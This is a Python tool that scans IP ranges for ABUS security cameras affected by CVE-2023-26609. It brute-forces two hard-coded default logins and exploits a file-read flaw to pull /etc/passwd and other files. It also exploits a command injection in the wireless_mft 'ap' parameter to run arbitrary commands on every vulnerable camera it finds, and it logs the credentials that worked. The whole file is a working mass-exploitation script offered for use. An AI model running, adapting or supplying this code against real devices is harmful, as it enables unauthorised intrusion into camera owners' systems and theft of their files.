#!/usr/bin/env python3
"""
ABUS Security Camera Scanner (CVE-2023-26609)
Scans IP ranges for vulnerable ABUS TVIP cameras

Exploit DB: https://www.exploit-db.com/exploits/51294
Author: d1g@segfault.net for NetworkSEC [NWSSA-001-2023]

Vulnerabilities:
- LFI: /cgi-bin/admin/fileread?READ.filePath=[filename]
- RCE: /cgi-bin/mft/wireless_mft?ap=irrelevant;[command]

Default credentials:
- admin:admin
- manufacture:erutcafunam
"""

import requests
import ipaddress
import argparse
from urllib.parse import quote
from concurrent.futures import ThreadPoolExecutor, as_completed

# Default credentials
CREDENTIALS = [
    ('admin', 'admin'),
    ('manufacture', 'erutcafunam')
]

# Timeouts
REQUEST_TIMEOUT = 5

def parse_ip_range(ip_range):
    """Parse IP range format like 213.159.127.128-213.159.127.223"""
    try:
        if '-' in ip_range:
            start_ip, end_ip = ip_range.split('-')
            start = ipaddress.IPv4Address(start_ip.strip())
            end = ipaddress.IPv4Address(end_ip.strip())
            
            # Generate all IPs in range
            current = int(start)
            end_int = int(end)
            ips = []
            while current <= end_int:
                ips.append(str(ipaddress.IPv4Address(current)))
                current += 1
            return ips
        else:
            # Single IP or CIDR
            network = ipaddress.ip_network(ip_range.strip(), strict=False)
            return [str(ip) for ip in network.hosts()]
    except Exception as e:
        print(f"Error parsing IP range '{ip_range}': {e}")
        return []

def load_ip_ranges(filename):
    """Load IP ranges from file"""
    all_ips = []
    try:
        with open(filename, 'r') as f:
            for line in f:
                line = line.strip()
                if line and not line.startswith('#'):
                    ips = parse_ip_range(line)
                    all_ips.extend(ips)
                    print(f"Loaded {len(ips)} IPs from: {line}")
    except FileNotFoundError:
        print(f"Error: File '{filename}' not found")
    except Exception as e:
        print(f"Error reading file: {e}")
    
    return all_ips

def check_lfi(ip, username, password):
    """Check for LFI vulnerability"""
    url = f"http://{ip}/cgi-bin/admin/fileread?READ.filePath=/etc/passwd"
    try:
        response = requests.get(url, auth=(username, password), timeout=REQUEST_TIMEOUT)
        if response.status_code == 200 and 'root:' in response.text:
            return True
    except:
        pass
    return False

def check_rce(ip, username, password):
    """Check for RCE vulnerability"""
    # URL encode the command injection
    cmd = "id"
    url = f"http://{ip}/cgi-bin/mft/wireless_mft?ap=test;{quote(cmd)}"
    try:
        response = requests.get(url, auth=(username, password), timeout=REQUEST_TIMEOUT)
        if response.status_code == 200 and ('uid=' in response.text or 'gid=' in response.text):
            return True
    except:
        pass
    return False

def scan_camera(ip):
    """Scan a single IP for vulnerable cameras"""
    results = {
        'ip': ip,
        'vulnerable': False,
        'lfi': False,
        'rce': False,
        'credentials': None
    }
    
    for username, password in CREDENTIALS:
        # Check LFI
        if check_lfi(ip, username, password):
            results['vulnerable'] = True
            results['lfi'] = True
            results['credentials'] = (username, password)
            break
    
    if results['lfi']:
        # Check RCE with found credentials
        username, password = results['credentials']
        if check_rce(ip, username, password):
            results['rce'] = True
    
    return results

def read_file(ip, username, password, filepath):
    """Read a file from vulnerable camera using LFI"""
    url = f"http://{ip}/cgi-bin/admin/fileread?READ.filePath={quote(filepath)}"
    try:
        response = requests.get(url, auth=(username, password), timeout=REQUEST_TIMEOUT)
        if response.status_code == 200:
            return response.text
    except Exception as e:
        return f"Error: {e}"
    return None

def execute_command(ip, username, password, command):
    """Execute command on vulnerable camera using RCE"""
    url = f"http://{ip}/cgi-bin/mft/wireless_mft?ap=test;{quote(command)}"
    try:
        response = requests.get(url, auth=(username, password), timeout=REQUEST_TIMEOUT)
        if response.status_code == 200:
            return response.text
    except Exception as e:
        return f"Error: {e}"
    return None

def main():
    parser = argparse.ArgumentParser(
        description='ABUS Security Camera Scanner (CVE-2023-26609)',
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
Examples:
  %(prog)s -f ips.txt                    # Scan IP ranges from file
  %(prog)s -f ips.txt -t 50              # Scan with 50 threads
  %(prog)s -f ips.txt --read /etc/passwd # Read file from vulnerable cameras
  %(prog)s -f ips.txt --cmd "id"         # Execute command on vulnerable cameras
        """
    )
    
    parser.add_argument('-f', '--file', required=True, help='File containing IP ranges (format: 213.159.127.128-213.159.127.223)')
    parser.add_argument('-t', '--threads', type=int, default=20, help='Number of concurrent threads (default: 20)')
    parser.add_argument('--timeout', type=int, default=5, help='Request timeout in seconds (default: 5)')
    parser.add_argument('--read', help='Read specified file from vulnerable cameras')
    parser.add_argument('--cmd', help='Execute command on vulnerable cameras')
    parser.add_argument('-o', '--output', help='Output file for results')
    parser.add_argument('-v', '--verbose', action='store_true', help='Verbose output')
    
    args = parser.parse_args()
    
    global REQUEST_TIMEOUT
    REQUEST_TIMEOUT = args.timeout
    
    print("=" * 70)
    print("ABUS Security Camera Scanner (CVE-2023-26609)")
    print("=" * 70)
    print()
    
    # Load IP ranges
    print(f"Loading IP ranges from: {args.file}")
    ips = load_ip_ranges(args.file)
    
    if not ips:
        print("No IPs to scan")
        return
    
    print(f"\nTotal IPs to scan: {len(ips)}")
    print(f"Threads: {args.threads}")
    print(f"Timeout: {args.timeout}s")
    print()
    print("Scanning...")
    print("-" * 70)
    
    vulnerable_cameras = []
    
    # Scan IPs with thread pool
    with ThreadPoolExecutor(max_workers=args.threads) as executor:
        future_to_ip = {executor.submit(scan_camera, ip): ip for ip in ips}
        
        completed = 0
        for future in as_completed(future_to_ip):
            ip = future_to_ip[future]
            try:
                result = future.result()
                completed += 1
                
                if result['vulnerable']:
                    vulnerable_cameras.append(result)
                    
                    status = []
                    if result['lfi']:
                        status.append('LFI')
                    if result['rce']:
                        status.append('RCE')
                    
                    creds = result['credentials']
                    cred_str = f"{creds[0]}:{creds[1]}" if creds else "unknown"
                    
                    print(f"[+] VULNERABLE: {ip} [{', '.join(status)}] - Credentials: {cred_str}")
                    
                    # Read file if specified
                    if args.read:
                        content = read_file(ip, creds[0], creds[1], args.read)
                        if content:
                            print(f"    [File: {args.read}]")
                            print(f"    {content[:500]}")
                    
                    # Execute command if specified
                    if args.cmd:
                        output = execute_command(ip, creds[0], creds[1], args.cmd)
                        if output:
                            print(f"    [Command: {args.cmd}]")
                            print(f"    {output[:500]}")
                
                elif args.verbose:
                    print(f"[-] Clean: {ip}")
                    
            except Exception as e:
                print(f"[!] Error scanning {ip}: {e}")
            
            # Progress indicator
            if completed % 10 == 0:
                print(f"Progress: {completed}/{len(ips)}", end='\r')
    
    print("\n" + "-" * 70)
    print(f"Scan complete. Found {len(vulnerable_cameras)} vulnerable cameras.")
    
    # Save results
    if args.output and vulnerable_cameras:
        with open(args.output, 'w') as f:
            f.write("ABUS Camera Scan Results\n")
            f.write("=" * 50 + "\n\n")
            for cam in vulnerable_cameras:
                creds = cam['credentials']
                cred_str = f"{creds[0]}:{creds[1]}" if creds else "unknown"
                f.write(f"IP: {cam['ip']}\n")
                f.write(f"Vulnerabilities: {'LFI' if cam['lfi'] else ''}{' ' if cam['lfi'] and cam['rce'] else ''}{'RCE' if cam['rce'] else ''}\n")
                f.write(f"Credentials: {cred_str}\n")
                f.write("-" * 30 + "\n")
        print(f"Results saved to: {args.output}")
    
    print("=" * 70)

if __name__ == '__main__':
    main()
